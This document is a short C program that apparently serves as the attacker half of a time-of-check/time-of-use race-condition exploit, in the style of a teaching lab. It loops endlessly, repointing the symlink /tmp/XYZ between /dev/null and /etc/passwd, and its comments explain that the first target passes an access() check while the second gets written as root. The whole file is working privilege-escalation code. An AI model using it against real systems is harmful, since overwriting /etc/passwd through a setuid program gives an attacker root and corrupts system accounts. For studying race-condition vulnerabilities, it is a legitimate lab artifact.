#include <unistd.h>

int main()
{
    while(1) {
        unlink("/tmp/XYZ");
        symlink("/dev/null", "/tmp/XYZ");   /* harmless target, passes access() */
        usleep(1000);

        unlink("/tmp/XYZ");
        symlink("/etc/passwd", "/tmp/XYZ"); /* real target, written as root */
        usleep(1000);
    }

    return 0;
}
